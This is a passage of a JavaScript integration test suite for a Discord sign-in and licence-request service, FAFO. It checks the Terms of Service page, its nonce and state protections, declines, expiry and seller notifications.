    try { return execFileSync(process.execPath, [...wrangler, "d1", "execute", "orbit-license", "--local", "--persist-to", join(tmp, "approval"), "--command", cmd, "--json"], { cwd: root, env, stdio: "pipe" }); }
    catch (e) {
      if (tries > 1 && /SQLITE_BUSY|database is locked/.test(String(e.stderr || "") + String(e.stdout || ""))) { execFileSync("sleep", ["1"]); return approvalSql(cmd, tries - 1); }
      throw e;
    }
  };
  const approvalRows = (cmd) => JSON.parse(approvalSql(cmd).toString())[0].results;
  // A test's trigger is created and dropped on the "approval" database by a side process (approvalSql/sqlRun) while one or
  // more `wrangler dev` workers hold that same database open. A test that drops its trigger and then reuses its sentinel
  // (expecting the operation to succeed now) needs the drop to have taken effect for the worker first: otherwise the worker
  // can still fire the just-dropped trigger and the reuse fails with a spurious SQLITE_CONSTRAINT_TRIGGER (a rare
  // cross-process schema race seen on CI). This makes the teardown deterministic: approvalSql already retries SQLITE_BUSY,
  // and this confirms the drop landed in the database file (so a drop that lost every BUSY retry can never silently leave
  // the trigger behind), then has the current worker run one post-drop statement that reads D1, so its connection has
  // observed the dropped schema before the test's next request. `name` is always a hard-coded literal here, never input.
  const dropTriggerVerified = async (name) => {
    for (let i = 0; i < 60; i++) {
      approvalSql(`DROP TRIGGER IF EXISTS ${name}`);
      if (approvalRows(`SELECT COUNT(*) AS n FROM sqlite_master WHERE type = 'trigger' AND name = '${name}'`)[0].n === 0) {
        // fetchAgain (not raw fetch) because a request right after a blocking side-process DB read often hits
        // UND_ERR_SOCKET (wrangler closed the idle connection, so it never reached the worker); swallowing that would
        // skip the warming read. Read the body so the connection is freed for the test's reuse request.
        try { await (await fetchAgain(BASE + "/licenses")).text(); } catch {}
        return;
      }
      await new Promise((r) => setTimeout(r, 100));
    }
    throw new Error(`dropTriggerVerified: ${name} would not drop`);
  };
  // The approval tests above used up most of the hour's 20 sign-ins from this address: theirs go an hour back first.
  approvalSql(`UPDATE requests SET created_at = created_at - 3600000 WHERE created_at > ${Date.now() - 3600000}`);
  const htmlEsc = (x) => String(x).replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
  // The acceptance as the seller reads it, US Eastern: "Accepted the Terms of Service (November 13, 2026 version) on Nov 17,
  // 2026, 2:05 PM EST".
  const ET = new Intl.DateTimeFormat("en-US", { timeZone: "America/New_York", year: "numeric", month: "short", day: "numeric", hour: "numeric", minute: "2-digit", hour12: true, timeZoneName: "short" });
  const etWhen = (t) => { const p = Object.fromEntries(ET.formatToParts(new Date(t)).map((x) => [x.type, x.value])); return `${p.month} ${p.day}, ${p.year}, ${p.hour}:${p.minute} ${p.dayPeriod} ${p.timeZoneName}`; };
  const acceptedLine = (at) => `Accepted the Terms of Service (November 13, 2026 version) on ${etWhen(at)}`;
  const applicationOf = async (name) => (await (await fetchAgain(BASE + "/admin/applications", { headers: { authorization: "Bearer test-admin-token" } })).json()).applications.find((a) => a.username === name);
  // Every part of the terms, word for word as src/terms.js has them.
  const assertTerms = (html) => {
    assert.ok(html.includes(`<h2>${htmlEsc(TERMS.title)}</h2>`), "the terms' title is the heading");
    assert.ok(html.includes(`<p>Effective ${TERMS.effective}</p>`));
    assert.ok(html.includes(`<p class="tos-short"><strong>In short:</strong> ${htmlEsc(TERMS.short)}</p>`), "the summary, set apart");
    for (const sec of TERMS.sections) {
      assert.ok(html.includes(`<h3><span class="n">${sec.n}</span> — ${htmlEsc(sec.title)}</h3>`), sec.n);
      for (const x of [].concat(sec.text || [])) assert.ok(html.includes(`<p>${htmlEsc(x)}</p>`), sec.n + " text");
      for (const x of sec.list || []) assert.ok(html.includes(`<li>${htmlEsc(x)}</li>`), sec.n + " list");
    }
    assert.equal(TERMS.sections.length, 7);
    assert.ok(html.includes(`<p class="tos-end">${htmlEsc(TERMS.end)}</p>`));
    assert.match(html, /<main class="terms">/); assert.match(html, /main\.terms\{max-width:640px\}/, "wide enough to read");
    assert.doesNotMatch(html, /<script[^>]+src=/, "no external scripts");
  };
  let kimState, kimR;
  await test("terms: a new user reads them after Discord, and the app keeps waiting (pending)", async () => {
    await new Promise((ok) => setTimeout(ok, 300));
    const posts = webhookPosts.length, tokens = tokenCalls.length;
    kimR = tRid();
    const { state, page, terms } = await signIn(kimR, "kim", "", { accept: false });
    kimState = state;
    assert.equal(terms, true); assert.equal(page.status, 200);
    assert.equal(page.headers.get("cache-control"), "no-store");
    const html = await page.text();
    assertTerms(html);
    assert.match(html, /<title>FAFO · FAFO \/\/ TERMS OF SERVICE<\/title>/);
    assert.ok(html.includes('<p class="small">Signed in as @kim</p>'));
    assert.ok(html.includes(TERMS_FORM));
    assert.ok(html.includes(`<input type="hidden" name="state" value="${htmlEsc(state)}">`), "the sign-in's state goes with the form");
    assert.match(nonceIn(html) || "", /^[A-Za-z0-9_-]{32}$/, "and a nonce only this page has");
    assert.ok(html.includes(`value="${htmlEsc(state)}">\n<input type="hidden" name="nonce" value="${nonceIn(html)}">`));
    assert.ok(html.includes(`<label class="tos-agree"><input type="checkbox" name="agree" value="1" id="tos-agree"><span>I've read and agree to FAFO's Terms of Service</span></label>`), "a real label");
    assert.ok(html.includes('<button class="ok" type="submit" name="action" value="accept" id="tos-accept">Accept and continue</button>'));
    assert.ok(html.includes('<button class="no" type="submit" name="action" value="decline">Decline</button>'));
    assert.match(html, /a\.disabled=!c\.checked/, "Accept and continue is off until the box is ticked");
    // The form goes once (a double click would show the second press's page, without the key with approval off), never by
    // turning the pressed button off (that leaves `action` out); free again when shown from the browser's cache.
    assert.ok(html.includes('c.form.addEventListener("submit",function(e){if(s){e.preventDefault();return;}s=true;setTimeout(function(){s=false;},10000);});'), "a second submit is cancelled");
    assert.ok(html.includes('window.addEventListener("pageshow",function(){s=false;f();});'));
    assert.doesNotMatch(html, /\.disabled=true|submitter/);
    assert.ok(html.includes("form.tos-form button.no{background:transparent;border:1px solid #c4372f;color:#ff8a80}"), "Decline is an outline, not the one bright button");
    assert.match(html, /This sign-in lasts 15 minutes from when you clicked Continue with Discord in FAFO\./);
    assert.doesNotMatch(html, /PVLT-|Back to FAFO|Request sent/);
    assert.deepEqual(await getJson("/discord/status/" + kimR), { status: "pending" });
    assert.equal(tokenCalls.length, tokens + 1);
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookPosts.length, posts, "nothing reaches the seller before they accept");
    assert.equal(await applicationOf("kim"), undefined, "no request yet");
    assert.deepEqual(approvalRows(`SELECT discord_id, username FROM terms_asks WHERE r = '${kimR}'`), [{ discord_id: USERS.kim.id, username: "kim" }]);
    assert.deepEqual(approvalRows(`SELECT status, discord_id FROM requests WHERE r = '${kimR}'`), [{ status: "terms", discord_id: USERS.kim.id }]);
    assert.deepEqual(approvalRows(`SELECT * FROM terms_accepts WHERE discord_id = '${USERS.kim.id}'`), [], "not accepted yet");
  });
  await test("terms: their page loaded again shows them again, without asking Discord again", async () => {
    const tokens = tokenCalls.length, nonce = termsNonces.get(kimState);
    for (const extra of ["&code=kim", "&code=kim&error=access_denied"]) {
      const res = await fetchAgain(`${BASE}/discord/callback?state=${encodeURIComponent(kimState)}${extra}`, { redirect: "manual" });
      assert.equal(res.status, 200, extra);
      const html = await res.text();
      assertTerms(html); assert.ok(html.includes(TERMS_FORM)); assert.ok(html.includes("Signed in as @kim"));
      assert.equal(nonceIn(html), nonce, "the same form");
    }
    assert.equal(tokenCalls.length, tokens, "the code isn't exchanged again");
    assert.deepEqual(await (await fetchAgain(BASE + "/discord/status/" + kimR)).json(), { status: "pending" });
  });
  // The state isn't a secret (whoever called /discord/start has it, in the address Discord was opened at), so a link to
  // Discord's sign-in with someone else's state would let them accept the terms for whoever signed in with it, or read
  // their name. Only the browser Discord sent back answers them: its code in the address, or the form's nonce.
  const assertElsewhere = async (res, what) => {
    assert.equal(res.status, 403, what);
    const html = await res.text();
    assert.ok(html.includes("<h2>Finish where you signed in</h2><p>Accept the terms on the page Discord opened, in the browser where you signed in with Discord. Or go back to FAFO and click Continue with Discord again.</p></main>"), what);
    assert.doesNotMatch(html, /kim|Signed in as|<form|name="nonce"|Effective /, what + ": no name, no form, no terms");
  };
  await test("terms: only the browser Discord sent back can answer them, never the state alone", async () => {
    const tokens = tokenCalls.length, posts = webhookPosts.length, nonce = termsNonces.get(kimState);
    for (const extra of ["", "&code=someone-else", "&code=kim2", "&error=access_denied"]) {
      await assertElsewhere(await fetchAgain(`${BASE}/discord/callback?state=${encodeURIComponent(kimState)}${extra}`, { redirect: "manual" }), "loaded again with " + (extra || "no code"));
    }
    assert.equal(tokenCalls.length, tokens, "a wrong code isn't exchanged either");
    for (const nonceSent of [null, "", "wrong-nonce-0123456789abcdefghij", nonce.slice(0, -1), nonce + "x"]) {
      for (const fields of [{ agree: "1", action: "accept" }, { action: "accept" }, { action: "decline" }, { agree: "1", action: "decline" }]) {
        await assertElsewhere(await termsPost(kimState, fields, nonceSent), `nonce ${JSON.stringify(nonceSent)}, ${JSON.stringify(fields)}`);
      }
    }
    // The code isn't a nonce, nor the nonce a code.
    await assertElsewhere(await termsPost(kimState, { agree: "1", action: "accept", code: "kim" }, null), "the code in the form");
    await assertElsewhere(await fetchAgain(`${BASE}/discord/callback?state=${encodeURIComponent(kimState)}&code=${encodeURIComponent(nonce)}`, { redirect: "manual" }), "the nonce as the code");
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookPosts.length, posts, "nothing reaches the seller");
    assert.deepEqual(await (await fetchAgain(BASE + "/discord/status/" + kimR)).json(), { status: "pending" }, "nothing declined");
    assert.equal(await applicationOf("kim"), undefined, "nothing accepted");
    assert.deepEqual(approvalRows(`SELECT * FROM terms_accepts WHERE discord_id = '${USERS.kim.id}'`), []);
    assert.deepEqual(approvalRows(`SELECT discord_id, nonce FROM terms_asks WHERE r = '${kimR}'`), [{ discord_id: USERS.kim.id, nonce }], "the ask waits for them");
    assert.equal(approvalRows(`SELECT code_hash FROM terms_asks WHERE r = '${kimR}'`)[0].code_hash.length, 64, "Discord's code only as a hash");
    // Their own page still works.
    const own = await (await fetchAgain(`${BASE}/discord/callback?state=${encodeURIComponent(kimState)}&code=kim`, { redirect: "manual" })).text();
    assert.ok(own.includes("Signed in as @kim")); assert.equal(nonceIn(own), nonce);
  });
  await test("terms: Accept and continue without the box ticked is refused, with the terms again", async () => {
    for (const fields of [{ action: "accept" }, { agree: "", action: "accept" }, {}]) {
      const res = await termsPost(kimState, fields);
      assert.equal(res.status, 400, JSON.stringify(fields));
      const html = await res.text();
      assertTerms(html);
      assert.ok(html.includes('<p class="err" id="tos-err" role="alert">Tick the box to accept the terms.</p>'));
      assert.ok(html.includes('id="tos-agree" aria-invalid="true" aria-describedby="tos-err" autofocus>'), "the box takes the focus, so the page opens at it");
      assert.ok(html.includes(`value="${htmlEsc(kimState)}"`));
    }
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(await applicationOf("kim"), undefined);
    assert.deepEqual(await (await fetchAgain(BASE + "/discord/status/" + kimR)).json(), { status: "pending" });
  });
  await test("terms: accepting sends the request to the seller, with the acceptance on it", async () => {
    const posts = webhookPosts.length, before = Date.now();
    const res = await termsPost(kimState, { agree: "1", action: "accept" });
    assert.equal(res.status, 200);
    const html = await res.text();
    assert.ok(html.includes("<h2>Request sent</h2><p>The seller will review your request. Once it&#39;s approved, FAFO activates by itself if it&#39;s waiting, or click Continue with Discord in FAFO again.</p></main>"),
      "the page a new user got before the terms, as it was");
    const s = await (await fetchAgain(BASE + "/discord/status/" + kimR)).json();
    assert.equal(s.status, "review"); assert.match(s.error, /approves/);
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(webhookPosts.length, posts + 1, "one post");
    const app = await applicationOf("kim");
    assert.equal(app.status, "pending");
    assert.equal(app.terms.version, "2026-11-13"); assert.ok(app.terms.at >= before && app.terms.at <= Date.now(), "when they accepted");
    const m = webhookPosts.at(-1).content;
    assert.ok(m.startsWith(`<@${OWNER}> 📝 **New FAFO key request** from **@kim** · Discord ID ${USERS.kim.id} · account created 2022-08-01\n${acceptedLine(app.terms.at)}\n[Review: approve or deny](`), m);
    assert.match(m, /Accepted the Terms of Service \(November 13, 2026 version\) on [A-Z][a-z]{2} \d{1,2}, \d{4}, \d{1,2}:\d\d [AP]M E[SD]T\n/);
    assert.equal(linkIn(m), app.review_url);
    assert.deepEqual(approvalRows(`SELECT discord_id, username, version FROM terms_accepts WHERE discord_id = '${USERS.kim.id}'`), [{ discord_id: USERS.kim.id, username: "kim", version: "2026-11-13" }]);
    assert.deepEqual(approvalRows(`SELECT * FROM terms_asks WHERE r = '${kimR}'`), [], "the ask is taken");
  });
  await test("terms: accepting again (the form sent twice, or the page loaded again) posts nothing more", async () => {
    const posts = webhookPosts.length, at = (await applicationOf("kim")).terms.at;
    for (const fields of [{ agree: "1", action: "accept" }, { action: "accept" }, { action: "decline" }]) {
      const res = await termsPost(kimState, fields);
      assert.equal(res.status, 200, JSON.stringify(fields));
      assert.ok((await res.text()).includes("<h2>Request sent</h2><p>The seller will review your request.</p></main>"));
    }
    const again = await (await fetchAgain(`${BASE}/discord/callback?state=${encodeURIComponent(kimState)}&code=kim`, { redirect: "manual" })).text();
    assert.match(again, /Request sent/); assert.doesNotMatch(again, /tos-form/);
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(webhookPosts.length, posts);
    assert.equal((await (await fetchAgain(BASE + "/discord/status/" + kimR)).json()).status, "review");
    assert.equal((await applicationOf("kim")).terms.at, at, "the first acceptance stays");
  });
  await test("terms: signing in again never shows them again, and posts nothing again", async () => {
    const posts = webhookPosts.length, r = tRid();
    const x = await signIn(r, "kim");
    assert.equal(x.terms, false);
    assert.match(await x.page.text(), /Request sent/);
    assert.equal((await getJson("/discord/status/" + r)).status, "review");
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookPosts.length, posts);
  });
  await test("terms: Accept and continue pressed twice at once finishes the sign-in once", async () => {
    await new Promise((ok) => setTimeout(ok, 300));
    const posts = webhookPosts.length, r = tRid();
    const { state, terms } = await signIn(r, "pia", "", { accept: false });
    assert.equal(terms, true);
    const both = await Promise.all([1, 2].map(() => termsPost(state, { agree: "1", action: "accept" })));
    for (const res of both) { assert.equal(res.status, 200); assert.match(await res.text(), /<h2>Request sent<\/h2>/); }
    assert.equal((await getJson("/discord/status/" + r)).status, "review");
    await new Promise((ok) => setTimeout(ok, 500));
    assert.equal(webhookPosts.length, posts + 1, "one post");
    assert.match(webhookPosts.at(-1).content, /@pia/);
  });
  // A request from before the terms (every sign-in in this database went through them): olga's, posted then.
  const OLGA = snowflake(Date.parse("2021-01-15"));
  await test("terms: the review page shows the acceptance, and a request from before doesn't", async () => {
    approvalSql(`INSERT INTO applications (discord_id, username, review_token, created_at, webhook_message_id) VALUES ('${OLGA}', 'olga', 'olga-review-token-0123456789', ${Date.now() - 86400000}, 'msg-olga')`);
    const kim = await applicationOf("kim"), olga = await applicationOf("olga");
    const html = await (await fetchAgain(kim.review_url)).text();
    // Both in Eastern time, as the channel's post and the Billing page have them.
    assert.ok(html.includes(`Requested ${etWhen(kim.created_at)}<br>${htmlEsc(acceptedLine(kim.terms.at))}</p>`), "under when it was requested");
    assert.doesNotMatch(html, /UTC/);
    assert.match(html, /Waiting for your decision/);
    assert.equal(olga.terms, null);
    const old = await (await fetchAgain(olga.review_url)).text();
    assert.match(old, /@olga/); assert.ok(old.includes(`Requested ${etWhen(olga.created_at)}</p>`)); assert.doesNotMatch(old, /Terms of Service|UTC/);
  });
  await test("terms: the decision's edit keeps the acceptance, and from before it says nothing new", async () => {
    const kim = await applicationOf("kim"), olga = await applicationOf("olga");
    await reviewPost(olga.review_url, "deny");
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(webhookEdits.at(-1).id, "msg-olga");
    assert.equal(webhookEdits.at(-1).content, `⛔ **Denied** · **@olga** · Discord ID ${OLGA} · account created 2021-01-15\n[Change decision](${olga.review_url})`, "as before");
    await reviewPost(kim.review_url, "deny");
    await new Promise((ok) => setTimeout(ok, 400));
    const e = webhookEdits.at(-1).content;
    assert.ok(e.startsWith(`⛔ **Denied** · **@kim** · Discord ID ${USERS.kim.id} · account created 2022-08-01\n${acceptedLine(kim.terms.at)}\n[Change decision](${kim.review_url})`), e);
    assert.ok(!e.includes("<@"), "an edit doesn't ping");
    const r = tRid(), x = await signIn(r, "kim");
    assert.equal(x.terms, false, "a denied user is told so, never the terms");
    assert.equal(x.page.status, 403); assert.match(await x.page.text(), /Request declined/);
  });
  await test("terms: Decline ends the sign-in, and the app hears why", async () => {
    await new Promise((ok) => setTimeout(ok, 300));
    const posts = webhookPosts.length, r = tRid();
    const { state, page, terms } = await signIn(r, "lou", "", { accept: false });
    assert.equal(terms, true);
    assert.ok((await page.text()).includes('<p class="small">Signed in as @lou&amp;&lt;b&gt;&quot;x&quot;&lt;/b&gt;</p>'), "the name is escaped");
    const res = await termsPost(state, { action: "decline" });
    assert.equal(res.status, 200);
    const html = await res.text();
    const msg = "You need to accept FAFO's Terms of Service to get a key. Click Continue with Discord in FAFO to start again.";
    assert.match(html, /<title>FAFO · Terms not accepted<\/title>/);
    assert.ok(html.includes(`<h2>Terms not accepted</h2><p>${htmlEsc(msg)}</p></main>`)); assert.doesNotMatch(html, /Back to FAFO/);
    assert.deepEqual(await getJson("/discord/status/" + r), { status: "error", error: msg });
    for (const fields of [{ agree: "1", action: "accept" }, { action: "decline" }]) {
      const again = await termsPost(state, fields);
      assert.equal(again.status, 400);
      assert.ok((await again.text()).includes(`<h2>Something went wrong</h2><p>${htmlEsc(msg)}</p>`), "as the callback says for it");
    }
    const reload = await (await get(`/discord/callback?state=${encodeURIComponent(state)}&code=lou`)).text();
    assert.match(reload, /Something went wrong/); assert.ok(reload.includes(htmlEsc(msg)));
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookPosts.length, posts, "nothing reaches the seller");
    assert.equal(await applicationOf('lou&<b>"x"</b>'), undefined);
    assert.deepEqual(approvalRows(`SELECT * FROM terms_accepts WHERE discord_id = '${USERS.lou.id}'`), [], "nothing accepted");
  });
  await test("terms: from the web version, Back to FAFO once they're accepted or declined", async () => {
    await new Promise((ok) => setTimeout(ok, 300));
    const posts = webhookPosts.length;
    const r = tRid(), x = await webSignIn(r, "nia", "https://app.fafoaco.com", "", { accept: false });
    assert.equal(x.terms, true);
    const termsHtml = await x.page.text();
    assertTerms(termsHtml); assert.doesNotMatch(termsHtml, /Back to FAFO/, "the terms page itself goes on to the form");
    const res = await termsPost(x.state, { agree: "1", action: "accept" });
    const html = await res.text();
    assert.equal(res.status, 200);
    assert.match(html, /Request sent/); assert.match(html, /The seller approves new accounts by hand\. Once you&#39;re approved, FAFO goes on by itself/);
    assert.ok(html.includes('location.replace("https://app.fafoaco.com/")'), "Back to FAFO on its address");
    assert.equal((await getJson("/discord/status/" + r)).status, "review");
    const again = await (await termsPost(x.state, { agree: "1", action: "accept" })).text();
    assert.match(again, /Request sent/); assert.match(again, /Back to FAFO/);
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(webhookPosts.length, posts + 1);
    assert.match(webhookPosts.at(-1).content, /@nia[^\n]*\nAccepted the Terms of Service \(November 13, 2026 version\) on /);
    // Lou, still new (they declined), gets the terms again, and declines from the web version.
    const y = await webSignIn(tRid(), "lou", "https://app.orbit-app.workers.dev", "", { accept: false });
    assert.equal(y.terms, true, "declining doesn't count as accepting: the terms again");
    const no = await (await termsPost(y.state, { action: "decline" })).text();
    assert.match(no, /Terms not accepted/); assert.ok(no.includes('location.replace("https://app.orbit-app.workers.dev/")'));
  });
  await test("terms: a sign-in left at the terms past 15 minutes has expired", async () => {
    const r = tRid(), x = await signIn(r, "max", "", { accept: false });
    assert.equal(x.terms, true);
    approvalSql(`UPDATE requests SET created_at = created_at - ${16 * 60000} WHERE r = '${r}'`);
    const res = await termsPost(x.state, { agree: "1", action: "accept" });
    assert.equal(res.status, 400);
    assert.match(await res.text(), /This sign-in expired/);
    const reload = await fetchAgain(`${BASE}/discord/callback?state=${encodeURIComponent(x.state)}&code=max`, { redirect: "manual" });
    assert.equal(reload.status, 400); assert.match(await reload.text(), /This sign-in expired/);
    assert.equal((await fetchAgain(BASE + "/discord/status/" + r)).status, 404);
    assert.equal(await applicationOf("max"), undefined);
    assert.deepEqual(approvalRows(`SELECT * FROM terms_accepts WHERE discord_id = '${USERS.max.id}'`), []);
  });
  await test("terms: people with a key, a request from before or a denial never see them", async () => {
    // As if they'd signed in before the terms: no acceptance.
    approvalSql(`DELETE FROM terms_accepts WHERE discord_id IN ('${USERS.dave.id}', '${USERS.gina.id}', '${USERS.erin.id}')`);
    const posts = webhookPosts.length;
    const d = await signIn(tRid(), "dave");
    assert.equal(d.terms, false); assert.match(await d.page.text(), /all set/);
    const g = await signIn(tRid(), "gina");
    assert.equal(g.terms, false); assert.match(await g.page.text(), /Request sent/);
    const e = await signIn(tRid(), "erin");
    assert.equal(e.terms, false); assert.equal(e.page.status, 403);
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookPosts.length, posts);
    assert.deepEqual(approvalRows(`SELECT COUNT(*) AS n FROM terms_accepts WHERE discord_id IN ('${USERS.dave.id}', '${USERS.gina.id}', '${USERS.erin.id}')
      UNION ALL SELECT COUNT(*) FROM terms_asks WHERE discord_id IN ('${USERS.dave.id}', '${USERS.gina.id}', '${USERS.erin.id}')`).map((x) => x.n), [0, 0], "never asked");
  });
  await test("terms: the form takes only POST, and a wrong or large one goes nowhere", async () => {
    const g = await fetchAgain(BASE + "/discord/terms", { redirect: "manual" });
    assert.equal(g.status, 405); assert.equal(g.headers.get("allow"), "POST");
    // The address a page after the form shows, entered again: no state, so nothing about the sign-in, but not blank.
    const gHtml = await g.text();
    assert.ok(gHtml.includes("<h2>Not allowed</h2><p>This address only takes the terms form, so there&#39;s nothing to show here. Go back to FAFO.</p>"));
    assert.doesNotMatch(gHtml, /<form|Back to FAFO/);
    assert.equal((await get("/discord/terms", { method: "PUT", body: "state=x" })).status, 405);
    for (const fields of [{ state: "nope", agree: "1", action: "accept" }, { agree: "1" }]) {
      const res = await fetchAgain(BASE + "/discord/terms", { method: "POST", body: new URLSearchParams(fields) });
      assert.equal(res.status, 400); assert.match(await res.text(), /This sign-in expired/);
    }
    // A pending sign-in (it never reached the terms) can't skip Discord's step through the form.
    const r = tRid(), start = await get("/discord/start?r=" + r), state = new URL(start.headers.get("location")).searchParams.get("state");
    const skip = await termsPost(state, { agree: "1", action: "accept" });
    assert.equal(skip.status, 400); assert.match(await skip.text(), /This sign-in expired/);
    assert.deepEqual(await getJson("/discord/status/" + r), { status: "pending" });
    const big = await fetchAgain(BASE + "/discord/terms", { method: "POST", body: "state=" + "x".repeat(5000) });
    assert.equal(big.status, 413);
  });
  // The hour's 20 sign-ins from this address: the ones so far go an hour back, so the ones after have room.
  approvalSql(`UPDATE requests SET created_at = created_at - 3600000 WHERE r IN (${termsRs.map((r) => `'${r}'`).join(", ")})`);
  // Two sign-ins of one new user (two tabs, two FAFOs) both wait at the terms. Accepted in one, the request is decided
  // before they accept in the other, which then goes as the callback would for them now: declined, or their key turned off.
  await test("terms: accepted in a second sign-in after a denial, it's declined, and nothing is posted again", async () => {
    await new Promise((ok) => setTimeout(ok, 300));
    const r1 = tRid(), r2 = tRid();
    const x1 = await signIn(r1, "rae", "", { accept: false }), x2 = await signIn(r2, "rae", "", { accept: false });
    assert.equal(x1.terms, true); assert.equal(x2.terms, true, "not accepted yet, so the second shows them too");
    assert.match(await (await termsPost(x1.state, { agree: "1", action: "accept" })).text(), /Request sent/);
    await new Promise((ok) => setTimeout(ok, 400));
    const app = await applicationOf("rae"), at = app.terms.at;
    await reviewPost(app.review_url, "deny");
    await new Promise((ok) => setTimeout(ok, 300));
    const posts = webhookPosts.length;
    const res = await termsPost(x2.state, { agree: "1", action: "accept" });
    assert.equal(res.status, 403);
    assert.ok((await res.text()).includes(`<h2>Request declined</h2><p>${htmlEsc("Your request for a key was declined. Contact the seller if you think this is a mistake.")}</p>`));
    assert.deepEqual(await getJson("/discord/status/" + r2), { status: "error", error: "Your request for a key was declined. Contact the seller if you think this is a mistake." });
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookPosts.length, posts, "nothing posted again");
    assert.equal((await applicationOf("rae")).terms.at, at, "the first acceptance stays");
    assert.deepEqual(approvalRows(`SELECT COUNT(*) AS n FROM terms_asks WHERE discord_id = '${USERS.rae.id}'`), [{ n: 0 }]);
  });
  await test("terms: accepted in a second sign-in after their key was turned off, it says so", async () => {
    await new Promise((ok) => setTimeout(ok, 300));
    const r1 = tRid(), r2 = tRid();
    const x1 = await signIn(r1, "sol", "", { accept: false }), x2 = await signIn(r2, "sol", "", { accept: false });
    assert.equal(x1.terms, true); assert.equal(x2.terms, true);
    assert.match(await (await termsPost(x1.state, { agree: "1", action: "accept" })).text(), /Request sent/);
    await new Promise((ok) => setTimeout(ok, 400));
    await reviewPost((await applicationOf("sol")).review_url, "approve");
    assert.deepEqual(await (await admin("/admin/revoke", { discord_id: USERS.sol.id })).json(), { ok: true, changed: 1 });
    await new Promise((ok) => setTimeout(ok, 300));
    const posts = webhookPosts.length;
    const res = await termsPost(x2.state, { agree: "1", action: "accept" });
    assert.equal(res.status, 403);
    assert.ok((await res.text()).includes(`<h2>License turned off</h2><p>${htmlEsc("The license for this Discord account was turned off. Contact the seller for help.")}</p>`));
    assert.deepEqual(await getJson("/discord/status/" + r2), { status: "error", error: "The license for this Discord account was turned off. Contact the seller for help." });
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookPosts.length, posts);
    // Sol leaves no key behind for the tests after these.
    approvalSql(`DELETE FROM licenses WHERE discord_id = '${USERS.sol.id}'`);
    approvalSql(`DELETE FROM applications WHERE discord_id = '${USERS.sol.id}'`);
    approvalSql("UPDATE list_state SET version = version + 1 WHERE id = 1");
  });
  await test("terms: asks left over go with old sign-ins when a sign-in starts", async () => {
    const old = Date.now() - 7 * 24 * 3600000 - 86400000 - 60000, recent = Date.now() - 7 * 24 * 3600000;
    approvalSql(`INSERT INTO terms_asks (r, discord_id, username, nonce, code_hash, created_at) VALUES
      ('old-ask-0123456789abcdef', '1', 'gone', 'n1', 'h1', ${old}), ('kept-ask-0123456789abcdef', '2', 'kept', 'n2', 'h2', ${recent})`);
    const r = tRid(), start = await get("/discord/start?r=" + r);
    assert.equal(start.status, 302);
    let left;
    for (let i = 0; i < 20; i++) {
      await new Promise((ok) => setTimeout(ok, 200));
      left = approvalRows(`SELECT r FROM terms_asks WHERE r IN ('old-ask-0123456789abcdef', 'kept-ask-0123456789abcdef') ORDER BY r`).map((x) => x.r);
      if (left.length < 2) break;
    }
    assert.deepEqual(left, ["kept-ask-0123456789abcdef"], "older than REVIEW_TTL_MS and a day: gone");
    approvalSql(`DELETE FROM terms_asks WHERE r = 'kept-ask-0123456789abcdef'`);
  });
  await test("terms: GET /terms shows them to anyone, with no form", async () => {
    const res = await get("/terms");
    assert.equal(res.status, 200);
    assert.match(res.headers.get("content-type"), /^text\/html/);
    assert.equal(res.headers.get("cache-control"), "public, max-age=300");
    const html = await res.text();
    assertTerms(html);
    assert.doesNotMatch(html, /<form|Signed in as|<script/);
  });
  approvalSql(`UPDATE requests SET created_at = created_at - 3600000 WHERE r IN (${termsRs.map((r) => `'${r}'`).join(", ")})`);

  console.log("\nApproval switched off again, same database");
  stopWorker(workers.pop());
  await new Promise((r) => setTimeout(r, 1500));
  await startWorker("approval-off", APPROVAL_PORT + 1, ["REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "MIN_ACCOUNT_AGE_DAYS=0"], "approval");
  await test("denied accounts stay declined", async () => {
    const r = rid(); const { page, terms } = await signIn(r, "erin");
    assert.equal(terms, false, "never the terms");
    assert.equal(page.status, 403);
    assert.match((await getJson("/discord/status/" + r)).error, /declined/);
  });
  let frankKey;
  await test("new accounts get a key straight away again, once they accept the Terms of Service", async () => {
    await new Promise((ok) => setTimeout(ok, 300));
    const posts = webhookPosts.length, r = rid();
    const { state, page, terms } = await signIn(r, "frank", "", { accept: false });
    assert.equal(terms, true); assert.equal(page.status, 200);
    assert.ok((await page.text()).includes("Signed in as @frank"));
    assert.deepEqual(await getJson("/discord/status/" + r), { status: "pending" });
    const no = await termsPost(state, { action: "accept" });
    assert.equal(no.status, 400); assert.match(await no.text(), /Tick the box to accept the terms\./);
    assert.deepEqual(await getJson("/discord/status/" + r), { status: "pending" }, "no key without the box ticked");
    const res = await termsPost(state, { agree: "1", action: "accept" });
    assert.equal(res.status, 200);
    const html = await res.text();
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "issued"); assert.match(s.key, /^PVLT-/);
    assert.ok(html.includes(`<h2>You&#39;re all set</h2><p>Go back to FAFO. It activates by itself in a few seconds.</p><p class="small">Your license key, in case you need it later:</p><p class="key">${s.key}</p></main>`),
      "the key page a new user got before the terms, as it was");
    frankKey = s.key;
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(webhookPosts.length, posts + 1);
    assert.match(webhookPosts.at(-1).content, /New FAFO license issued to \*\*@frank\*\*/);
    // No request for the seller to see the acceptance on, so the notice says it.
    const { licenses } = await (await admin("/admin/licenses")).json();
    const fl = licenses.find((l) => l.username === "frank"), dl = licenses.find((l) => l.username === "dave");
    assert.equal(fl.terms.version, "2026-11-13"); assert.ok(fl.terms.at <= Date.now() && fl.terms.at > Date.now() - 60000);
    assert.equal(dl.terms, null, "a key from before the terms");
    assert.ok(licenses.every((l) => Object.keys(l).sort().join() === "discord_id,issued_at,license_key,revoked_at,terms,username"));
